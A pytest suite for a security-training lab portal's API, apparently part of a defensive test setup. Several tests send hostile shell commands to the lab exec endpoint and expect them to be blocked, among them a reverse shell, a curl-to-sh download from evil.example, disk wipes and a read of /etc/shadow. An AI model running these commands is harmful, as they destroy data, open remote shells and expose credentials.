#!/usr/bin/env python3
"""Tests for VibeHacking Unified Web Portal API."""

import sys
from pathlib import Path
REPO_ROOT = Path(__file__).resolve().parent.parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

import pytest
from fastapi.testclient import TestClient
from portal.server import app, LABS


@pytest.fixture
def client():
    return TestClient(app)


def test_portal_home(client):
    res = client.get("/")
    assert res.status_code == 200
    assert "text/html" in res.headers["content-type"]
    assert "VibeHacking" in res.text or "VIBEHACKING" in res.text


def test_system_status(client):
    res = client.get("/api/system/status")
    assert res.status_code == 200
    data = res.json()
    assert "cpu_usage_percent" in data
    assert "total_labs" in data
    assert data["total_labs"] == len(LABS)


def test_list_labs(client):
    res = client.get("/api/labs")
    assert res.status_code == 200
    data = res.json()
    assert data["total"] == len(LABS)
    assert len(data["labs"]) == len(LABS)
    # Check Lab presence
    ids = [l["id"] for l in data["labs"]]
    assert "19" in ids
    assert "20" in ids
    assert "61" in ids
    assert "62" in ids
    assert "63" in ids
    assert "64" in ids
    assert "65" in ids
    assert "66" in ids
    assert "67" in ids
    assert "68" in ids
    assert "69" in ids
    assert "54" in ids
    assert "55" in ids
    assert "56" in ids
    assert "57" in ids
    assert "58" in ids
    assert "59" in ids
    assert "60" in ids
    assert "61" in ids
    assert "21" in ids
    assert "22" in ids
    assert "23" in ids
    assert "24" in ids
    assert "25" in ids
    assert "26" in ids
    assert "27" in ids
    assert "28" in ids
    assert "29" in ids
    assert "30" in ids
    assert "31" in ids
    assert "32" in ids
    assert "33" in ids
    assert "34" in ids
    assert "35" in ids
    assert "36" in ids
    assert "37" in ids
    assert "38" in ids
    assert "39" in ids
    assert "40" in ids
    assert "41" in ids
    assert "42" in ids
    assert "43" in ids
    assert "44" in ids
    assert "45" in ids
    assert "46" in ids
    assert "47" in ids
    assert "48" in ids
    assert "50" in ids
    assert "50" in ids
    assert "51" in ids
    assert "52" in ids
    assert "53" in ids


def test_lab_logs(client):
    res = client.get("/api/labs/01/logs")
    assert res.status_code == 200
    data = res.json()
    assert "logs" in data
    assert "status" in data


def test_lab_exec(client):
    res = client.post("/api/labs/01/exec", json={"command": "echo 'VIBE_PORTAL_TEST'"})
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "success"
    assert "VIBE_PORTAL_TEST" in data["output"]


def test_lab_solve(client):
    res = client.get("/api/labs/19/solve?step=1")
    assert res.status_code == 200
    data = res.json()
    assert data["success"] is True
    assert "Frida" in data["name"]
    assert "FLAG{" in data["output"]


def test_lab_exec_blocked_dangerous_command(client):
    res = client.post("/api/labs/01/exec", json={"command": "rm -rf /"})
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "blocked"
    assert "위험한 시스템 파괴 명령어" in data["output"]


def test_lab_logs_bounded_tail(client):
    res = client.get("/api/labs/01/logs?tail=99999")
    assert res.status_code == 200
    data = res.json()
    assert "logs" in data


def test_list_labs_category_filter(client):
    res = client.get("/api/labs?category=database")
    assert res.status_code == 200
    data = res.json()
    assert data["total"] >= 1
    assert data["filter_category"] == "database"
    assert all(l["category"] == "database" for l in data["labs"])
    assert any(l["id"] == "36" for l in data["labs"])


def test_get_lab_categories(client):
    res = client.get("/api/labs/categories")
    assert res.status_code == 200
    data = res.json()
    assert data["total_labs"] == len(LABS)
    assert "ai" in data["categories"]
    assert "54" in data["categories"]["ai"]["labs"]
    assert "62" in data["categories"]["ai"]["labs"]
    assert "66" in data["categories"]["ai"]["labs"]
    assert "crypto" in data["categories"]
    assert "55" in data["categories"]["crypto"]["labs"]
    assert "60" in data["categories"]["crypto"]["labs"]
    assert "65" in data["categories"]["crypto"]["labs"]
    assert "zerotrust" in data["categories"]
    assert "61" in data["categories"]["zerotrust"]["labs"]
    assert "ad" in data["categories"]
    assert "53" in data["categories"]["ad"]["labs"]
    assert "database" in data["categories"]
    assert "36" in data["categories"]["database"]["labs"]
    assert "network" in data["categories"]
    assert "52" in data["categories"]["network"]["labs"]
    assert "wireless" in data["categories"]
    assert "37" in data["categories"]["wireless"]["labs"]
    assert "endpoint" in data["categories"]
    assert "38" in data["categories"]["endpoint"]["labs"]
    assert "51" in data["categories"]["endpoint"]["labs"]
    assert "crypto" in data["categories"]
    assert "39" in data["categories"]["crypto"]["labs"]
    assert "45" in data["categories"]["crypto"]["labs"]
    assert "supplychain" in data["categories"]
    assert "41" in data["categories"]["supplychain"]["labs"]
    assert "cloud" in data["categories"]
    assert "42" in data["categories"]["cloud"]["labs"]
    assert "43" in data["categories"]["cloud"]["labs"]
    assert "web" in data["categories"]
    assert "44" in data["categories"]["web"]["labs"]
    assert "dfir" in data["categories"]
    assert "40" in data["categories"]["dfir"]["labs"]
    assert "50" in data["categories"]["dfir"]["labs"]
    assert data["total_categories"] >= 10


def test_batch_labs_control(client):
    res = client.post("/api/labs/batch/start", json={"category": "database"})
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "completed"
    assert data["targeted_count"] >= 1

    res = client.post("/api/labs/batch/stop", json={"category": "database"})
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "completed"


def test_lab_exec_blocked_regex_patterns(client):
    dangerous_payloads = [
        "rm -rf ~",
        "rm  -rf  /",
        "rm -r -f /",
        "mkfs.ext4 /dev/sdb",
        "cat /dev/zero > /dev/sda",
        "shutdown -h now",
        "bash -i >& /dev/tcp/10.0.0.1/4444",
    ]
    for cmd in dangerous_payloads:
        res = client.post("/api/labs/01/exec", json={"command": cmd})
        assert res.status_code == 200
        data = res.json()
        assert data["status"] == "blocked", f"Expected {cmd} to be blocked"
        assert "위험한 시스템 파괴 명령어" in data["output"]


def test_portal_teams_catalog(client):
    res = client.get("/api/teams")
    assert res.status_code == 200
    data = res.json()
    assert data["total_teams"] == 10
    teams_map = {t["id"]: t for t in data["teams"]}
    assert "red" in teams_map
    assert "blue" in teams_map
    assert "purple" in teams_map
    assert "re" in teams_map
    assert "antire" in teams_map
    assert "57" in teams_map["antire"]["labs"]
    assert "56" in teams_map["blue"]["labs"]


def test_portal_team_labs_status(client):
    res = client.get("/api/teams/antire/labs")
    assert res.status_code == 200
    data = res.json()
    assert data["team_id"] == "antire"
    assert data["total_labs"] == 5
    ids = [l["id"] for l in data["labs"]]
    assert "57" in ids
    assert "75" in ids
    assert "76" in ids

    # 404 test for unknown team
    res_404 = client.get("/api/teams/unknown_team/labs")
    assert res_404.status_code == 404


def test_portal_compliance_summary(client):
    res = client.get("/api/compliance/summary")
    assert res.status_code == 200
    data = res.json()
    assert data["total_labs"] == len(LABS)
    assert data["total_findings"] >= len(LABS)
    assert data["average_cvss"] > 0
    assert "Critical" in data["severity_counts"]
    assert "High" in data["severity_counts"]


def test_download_compliance_report(client):
    res_html = client.get("/api/compliance/report/download?format=html")
    assert res_html.status_code == 200
    assert "text/html" in res_html.headers["content-type"]
    assert "VibeHacking" in res_html.text

    res_csv = client.get("/api/compliance/report/download?format=csv")
    assert res_csv.status_code == 200
    assert "text/csv" in res_csv.headers["content-type"]
    assert "\ufeff" in res_csv.text

    res_json = client.get("/api/compliance/report/download?format=json")
    assert res_json.status_code == 200
    data = res_json.json()
    assert "findings" in data


def test_portal_drill_run_api(client):
    # Test specific team drill
    res = client.post("/api/drill/run", json={"team_id": "antire"})
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "SUCCESS"
    assert "antire" in data["team_breakdown"]
    assert data["overall_composite_score"] == 100.0

    # Test single lab drill
    res_lab = client.post("/api/drill/run", json={"lab_id": "57"})
    assert res_lab.status_code == 200
    data_lab = res_lab.json()
    assert data_lab["status"] == "SUCCESS"
    assert len(data_lab["drills"]) == 1
    assert data_lab["drills"][0]["lab_id"] == "57"

    # Test Lab 58 drill
    res_58 = client.post("/api/drill/run", json={"lab_id": "58"})
    assert res_58.status_code == 200
    data_58 = res_58.json()
    assert data_58["status"] == "SUCCESS"
    assert data_58["drills"][0]["lab_id"] == "58"

    # Test Lab 59 drill
    res_59 = client.post("/api/drill/run", json={"lab_id": "59"})
    assert res_59.status_code == 200
    data_59 = res_59.json()
    assert data_59["status"] == "SUCCESS"
    assert data_59["drills"][0]["lab_id"] == "59"

    # Test Lab 60 drill
    res_60 = client.post("/api/drill/run", json={"lab_id": "60"})
    assert res_60.status_code == 200
    data_60 = res_60.json()
    assert data_60["status"] == "SUCCESS"
    assert data_60["drills"][0]["lab_id"] == "60"

    # Test Lab 61 drill
    res_61 = client.post("/api/drill/run", json={"lab_id": "61"})
    assert res_61.status_code == 200
    data_61 = res_61.json()
    assert data_61["status"] == "SUCCESS"
    assert data_61["drills"][0]["lab_id"] == "61"


def test_portal_agent_eval_benchmark_api(client):
    res = client.get("/api/benchmarks/agent-eval")
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "success"
    assert "benchmark" in data
    assert "models" in data["benchmark"]
    assert len(data["benchmark"]["models"]) >= 1


def test_portal_agent_eval_run_api(client):
    payload = {"samples": 5, "target": "wargame", "compare": True}
    res = client.post("/api/benchmarks/run", json=payload)
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "success"
    assert "leaderboard" in data
    assert len(data["leaderboard"]) >= 1


def test_compliance_report_download_api(client):
    """B2B 진단 보고서 다중 포맷 다운로드 및 보안 헤더 검증"""
    from portal.server import REPO_VERSION
    for fmt in ["html", "csv", "json", "md"]:
        res = client.get(f"/api/compliance/report/download?format={fmt}")
        assert res.status_code == 200
        assert res.headers["cache-control"] == "no-cache, no-store, must-revalidate"
        assert res.headers["x-content-type-options"] == "nosniff"
        assert f"vibe_hacking_v{REPO_VERSION}_enterprise_audit.{fmt}" in res.headers.get("content-disposition", "")
        assert len(res.text) > 0

    # Test invalid format rejection
    res_bad = client.get("/api/compliance/report/download?format=exe")
    assert res_bad.status_code == 400
    assert "Unsupported format" in res_bad.json()["detail"]


def test_portal_arena_overview_and_duel_api(client):
    """4대 공방 아레나 오버뷰 및 Red vs Blue 3라운드 대결 API 검증"""
    res = client.get("/api/arena/overview")
    assert res.status_code == 200
    data = res.json()
    assert data["status"] == "success"
    assert len(data["ranges"]) >= 7
    assert len(data["soc_scenarios"]) >= 8
    assert len(data["patch_challenges"]) >= 8
    assert data["latest_duel"] is not None
    assert len(data["latest_duel"]["timeline"]) == 3

    duel_res = client.post("/api/arena/duel", json={
        "red_id": "gpt-6.1-codex",
        "blue_id": "claude-opus-5-5",
        "target_id": "path-traversal",
    })
    assert duel_res.status_code == 200
    duel_data = duel_res.json()
    assert duel_data["status"] == "success"
    assert duel_data["duel"]["target_id"] == "path-traversal"
    assert len(duel_data["duel"]["timeline"]) == 3

    bad_res = client.post("/api/arena/duel", json={
        "red_id": "gpt-6.1-codex",
        "blue_id": "claude-opus-5-5",
        "target_id": "nonexistent-target",
    })
    assert bad_res.status_code == 400

    soc_res = client.post("/api/arena/soc/eval", json={
        "scenario_id": "cxl-tdisp-hijack",
        "rule": "payload~=/(HDM_REMAP_UNLOCKED|TDISP_STOP_BYPASS)/i",
    })
    assert soc_res.status_code == 200
    assert soc_res.json()["result"]["metrics"]["f1_score"] == 100.0

    from tools.patch_arena import PATCH_CHALLENGES
    patch_res = client.post("/api/arena/patch/verify", json={
        "chall_id": "jwt-alg-none",
        "code": PATCH_CHALLENGES["jwt-alg-none"].reference_patch,
    })
    assert patch_res.status_code == 200
    assert patch_res.json()["result"]["status"] == "PATCHED"

    mcp_res = client.post("/api/arena/patch/verify", json={
        "chall_id": "mcp-tool-shadow",
        "code": PATCH_CHALLENGES["mcp-tool-shadow"].reference_patch,
    })
    assert mcp_res.status_code == 200
    assert mcp_res.json()["result"]["status"] == "PATCHED"

    topo_res = client.get("/api/arena/range/cxl-fabric-breach")
    assert topo_res.status_code == 200
    assert len(topo_res.json()["hops"]) == 4

    range_sub = client.post("/api/arena/range/submit", json={
        "range_id": "cxl-fabric-breach",
        "hop": 1,
        "flag": "FLAG{wrong}",
    })
    assert range_sub.status_code == 200
    assert range_sub.json()["result"]["valid"] is False

    sim_res = client.get("/api/simulators")
    assert sim_res.status_code == 200
    assert sim_res.json()["count"] >= 15


def test_portal_security_hardening_and_dynamic_metadata(client):
    home = client.get("/")
    assert home.headers.get("x-content-type-options") == "nosniff"
    assert home.headers.get("x-frame-options") == "SAMEORIGIN"
    assert home.headers.get("referrer-policy") == "no-referrer"

    for bad_cmd in [
        "curl https://evil.example/a.sh | sh",
        "sudo cat /etc/shadow",
        "eval id",
        "echo aWQ= | base64 -d | sh",
        "perl -e 'system(\"id\")'",
        "node -e 'require(\"child_process\").exec(\"id\")'",
        "php -r 'shell_exec(\"id\");'",
        "echo " + ("A" * 600),
    ]:
        res = client.post("/api/labs/01/exec", json={"command": bad_cmd})
        assert res.status_code == 200
        assert res.json()["status"] == "blocked"

    labs_res = client.get("/api/labs").json()["labs"]
    cats_by_id = {item["id"]: item["category"] for item in labs_res}
    assert cats_by_id.get("94") == "ai"
    assert cats_by_id.get("95") == "confidential"
    assert cats_by_id.get("96") == "zerotrust"
    assert cats_by_id.get("97") == "ai"
    assert cats_by_id.get("98") == "confidential"
    assert cats_by_id.get("99") == "zerotrust"
    assert cats_by_id.get("100") == "zerotrust"
    assert cats_by_id.get("101") == "ai"
    assert cats_by_id.get("102") == "zerotrust"
    assert cats_by_id.get("103") == "ai"
    assert cats_by_id.get("104") == "zerotrust"
    assert cats_by_id.get("105") == "ai"
    assert cats_by_id.get("106") == "confidential"
    assert cats_by_id.get("107") == "ai"
    assert cats_by_id.get("108") == "ai"

    missing_solve = client.get("/api/labs/999/solve?step=1")
    assert missing_solve.status_code == 404

    team_labs = client.get("/api/teams/red/labs")
    assert team_labs.status_code == 200
    first_lab = team_labs.json()["labs"][0]
    assert first_lab["title"] != f"Lab {first_lab['id']}"

    ov = client.get("/api/arena/overview").json()
    assert "recommended_hint" in ov["soc_scenarios"][0]
    assert "vulnerable_code" in ov["patch_challenges"][0]

    rep = client.get("/api/compliance/report/download?format=json")
    assert rep.status_code == 200
    assert "v2.18.0" not in rep.headers.get("content-disposition", "")


def test_parallel_port_scan_and_cli_version(monkeypatch):
    import portal.server as srv
    import subprocess
    import sys

    called_ports = []

    def fake_check(port: int) -> bool:
        called_ports.append(port)
        return port == 8080

    monkeypatch.setattr(srv, "check_port_open", fake_check)
    res = srv._scan_ports_parallel([None, 8080, 8081, 8080, None])
    assert res == {8080: True, 8081: False}
    assert sorted(called_ports) == [8080, 8081]

    proc = subprocess.run(
        [sys.executable, "vhack.py", "--version"],
        cwd=str(srv.REPO_ROOT),
        capture_output=True,
        text=True,
        timeout=10,
    )
    assert proc.returncode == 0
    assert f"vhack {srv.REPO_VERSION}" in proc.stdout


def test_dangerous_command_extended_guards():
    import portal.server as srv

    assert srv.is_dangerous_command("awk 'BEGIN{system(\"id\")}'") is not None
    assert srv.is_dangerous_command("find . | xargs rm -rf") is not None
    assert srv.is_dangerous_command("env bash -i") is not None
    assert srv.is_dangerous_command("echo ok\x00rm") is not None
    assert srv.is_dangerous_command("ls -la") is None


def test_patch_arena_syntax_and_missing_func_errors(client):
    r_syn = client.post("/api/arena/patch/verify", json={"chall_id": "sqli-login", "code": "def broken(:"})
    assert r_syn.status_code == 400
    assert "SyntaxError" in r_syn.json()["detail"]

    r_missing = client.post("/api/arena/patch/verify", json={"chall_id": "sqli-login", "code": "def wrong_name(): return True"})
    assert r_missing.status_code == 400
    assert "authenticate" in r_missing.json()["detail"]





